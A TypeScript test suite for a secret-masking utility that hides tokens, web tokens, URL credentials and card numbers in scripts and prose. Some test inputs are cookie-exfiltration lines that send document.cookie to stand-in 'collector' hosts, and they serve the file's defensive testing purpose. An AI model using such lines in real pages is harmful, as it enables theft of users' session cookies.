import { MASKED_VALUE, maskProseSecrets, maskScriptSecrets } from "./script-mask";

function assert(condition: boolean, message: string): void {
  if (!condition) {
    throw new Error(message);
  }
}

// Synthetic key-shaped values, assembled so the source holds no key literal.
const TOKEN = ["ghp", "sampletoken0000"].join("_");
const OPAQUE = ["a1B2c3D4e5F6", "g7H8i9J0k1L2"].join("");
const READ = "document.cookie";
const PAD = "1234567890123456789";

function hides(script: string, secret: string, label: string): string {
  const shown = maskScriptSecrets(script);
  assert(!shown.includes(secret), `T-SMK ${label}: the value stays hidden`);
  assert(shown.includes(MASKED_VALUE), `T-SMK ${label}: the hidden value is marked`);
  return shown;
}

function keeps(script: string, code: string, label: string): string {
  const shown = maskScriptSecrets(script);
  assert(shown.includes(code), `T-SMK ${label}: "${code}" stays visible`);
  return shown;
}

// T-SMK-1: a known prefix after `key=` is still a key; the name stays.
keeps(hides(`send('token=${TOKEN}')`, TOKEN, "1 assignment"), "token=", "1 assignment name");

// T-SMK-2: padding a read with digits hides only the digits, never the read.
const padded = keeps(`fetch('//example.test/?'+${READ}+${PAD})`, `${READ}+`, "2 padded read");
assert(!padded.includes(PAD), "T-SMK 2: the digit run is hidden");

// T-SMK-3: braces, quotes, comments, regular expressions and line separators
// cannot shift what is hidden, because nothing is parsed.
for (const [script, label] of [
  [`send(\`\${'}'+${READ}+${PAD}}\`)`, "3 quoted brace"],
  [`/* ' */ send(${READ}+${PAD}) /* ' */`, "3 comment quote"],
  [`// note send(${READ}+${PAD});`, "3 line separator"],
  [`if (ok) /'/.test(x); send(${READ}+${PAD});`, "3 regex after paren"],
  [`// script\n/*\n\n// function\nsend(${READ}+${PAD})`, "3 joined fields"],
] as const) {
  keeps(script, `${READ}+`, label);
}
for (const [script, label] of [
  [`send(\`\${fetch('${TOKEN}')}\`)`, "3 nested literal"],
  [`/* don't */ send('${TOKEN}')`, "3 comment before key"],
  [`const of = 4; of / 2; send('${TOKEN}');`, "3 division by of"],
  [`send(\`\${'{'}${TOKEN}\`)`, "3 quoted open brace"],
] as const) {
  hides(script, TOKEN, label);
}

// T-SMK-4: a long random word is hidden; a long readable name is not.
hides(`send('${OPAQUE}')`, OPAQUE, "4 opaque word");
keeps("load_user_profile_settings_page()", "load_user_profile_settings_page()", "4 readable name");

// T-SMK-5: a URL keeps its scheme and host but not its user name and password.
const host = "https://a1b2c3d4e5f6g7h8i9j0k1l2.collector.example.test";
keeps(`fetch('${host}/?c=' + ${READ})`, host, "5 key-shaped host");
const credential = ["user", "p4ssW0rdSample"].join(":");
const withUser = hides(`fetch('https://${credential}@collector.example.test/x')`, credential, "5 user info");
assert(withUser.includes("@collector.example.test"), "T-SMK 5: the host after the user info stays");

// T-SMK-6: property access after a key is not swallowed.
keeps(`const n = '${TOKEN}'.length;`, "'.length", "6 property after key");

// T-SMK-7: a hidden word never covers a call, a property or a subtraction.
const SUBTRACT = "sk-offset1-total2";
keeps(`run(${SUBTRACT})`, SUBTRACT, "7 short hyphenated words");
const CALLED = ["a1b2c3d4e5f6", "g7h8i9j0k1l2"].join("");
keeps(`${CALLED}(${READ})`, `${CALLED}(${READ})`, "7 called function");
keeps(`x.${CALLED}.cookie`, `.${CALLED}.cookie`, "7 property name");
keeps(`eyJabc.location.assign(u)`, ".location.assign(u)", "7 dots after a prefix");

// T-SMK-8: URL credentials are hidden through the last "@", in protocol-relative
// URLs too, unless they are template code.
const pair = ["us", "er:p4ss@w0rdSample"].join("");
const lastAt = hides(`fetch('https://${pair}@collector.example.test/x')`, "w0rdSample", "8 last at");
assert(lastAt.includes("@collector.example.test/x"), "T-SMK 8: host after the last at stays");
hides(`fetch('//${credential}@collector.example.test/x')`, credential, "8 protocol relative");
keeps("fetch(`https://${user}:${pass}@collector.example.test`)", "${user}:${pass}@", "8 template user info");
keeps("// see docs@example.test for help", "docs@example.test", "8 comment left alone");

// T-SMK-9: every part of a web token is hidden and its dots stay.
const JWT_PARTS = ["eyJhbGciOi1", "eyJzdWIiOi2Mn0", "c2lnbmF0dXJl3c2FtcGxlcGFydA"];
const jwtShown = hides(`send('${JWT_PARTS.join(".")}')`, JWT_PARTS[1], "9 web token");
assert(!jwtShown.includes(JWT_PARTS[2]), "T-SMK 9: the token's last part is hidden");
assert(jwtShown.includes(`${MASKED_VALUE}.${MASKED_VALUE}.${MASKED_VALUE}`), "T-SMK 9: the dots stay");

// T-SMK-10: a comment before "(" still marks a call; card digits before "(" are still hidden.
keeps(`${CALLED} /* note */ (${READ})`, `${CALLED} /* note */ (`, "10 comment before call");
hides("send('4111 1111 1111 1111 (primary)')", "4111 1111 1111 1111", "10 card before paren");

// T-SMK-11: a long run of letters is masked in linear time.
const started = Date.now();
maskScriptSecrets(`${"a".repeat(200000)}()`);
maskScriptSecrets("a".repeat(200000));
assert(Date.now() - started < 2000, "T-SMK 11: a long run of letters stays fast");

// T-SMK-12: many comments after a word are skipped in linear time.
const commentsStarted = Date.now();
maskScriptSecrets(`${CALLED}/*${"*//*".repeat(50000)}`);
assert(Date.now() - commentsStarted < 2000, "T-SMK 12: repeated comments stay fast");

// T-SMK-13: unclosed comments after many words stay linear.
const lineStarted = Date.now();
maskScriptSecrets(`${CALLED}//`.repeat(20000));
maskScriptSecrets(`${CALLED}/*`.repeat(20000));
assert(Date.now() - lineStarted < 2000, "T-SMK 13: unclosed comments after words stay fast");

// T-SMK-14: a token-shaped member chain that is called stays visible.
const chain = ["eyJ", "abc12.", "decoder12.", "callMethod", "1234567890ab"].join("");
const chainShown = maskScriptSecrets(`()=>${chain}(document.cookie)`);
assert(chainShown.includes(chain) && !chainShown.includes(MASKED_VALUE), "T-SMK 14: a called chain stays visible");
assert(maskScriptSecrets(`const t = "${chain}";`).includes(MASKED_VALUE), "T-SMK 14b: the same chain as a value is hidden");

// T-SMK-15: in plain language a key that starts with two slashes is hidden, and a web address is not.
const slashed = `//${"aB3/".repeat(9)}xY`;
for (const before of ['key "', "key (", "key=", "a,", "", "key:"]) {
  const shown = maskProseSecrets(`${before}${slashed} now`);
  assert(shown === `${before}${MASKED_VALUE} now`, `T-SMK 15: a key after ${JSON.stringify(before)} is hidden`);
}
const address = `https:${slashed}`;
assert(maskProseSecrets(address).startsWith("https://aB3/"), "T-SMK 15b: a web address keeps its host");
const account = maskProseSecrets(`"//${"aB3".repeat(12)}xY:${"p".repeat(6)}@host.test/"`);
assert(account === `"//${MASKED_VALUE}@host.test/"`, "T-SMK 15c: user info before a host is hidden whole");

// T-SMK-16: in plain language a template with a slash in the user info is hidden with it.
const templated = maskProseSecrets("open https://user:${env/NAME}@host.test/path");
assert(templated === `open https://${MASKED_VALUE}@host.test/path`, "T-SMK 16: the user info is hidden whole");
assert(
  maskScriptSecrets("`https://user:${env/NAME}@host.test/path`").includes("${env/NAME}"),
  "T-SMK 16b: a template in a script stays visible",
);
const templateStarted = Date.now();
maskProseSecrets(`https://${"${".repeat(50000)}`);
assert(Date.now() - templateStarted < 2000, "T-SMK 16c: unclosed templates stay fast");

const templateKey = "a1B2c3D4".repeat(3);
assert(
  !maskProseSecrets("open https://${a/" + templateKey + "}/x").includes(templateKey),
  "T-SMK 17: a key inside a host placeholder stays hidden",
);
assert(
  maskProseSecrets("Open //demo:shortpass@host.test/path") === `Open //${MASKED_VALUE}@host.test/path`,
  "T-SMK 18: protocol-relative credentials after prose whitespace stay hidden",
);
console.log("script-mask tests passed");
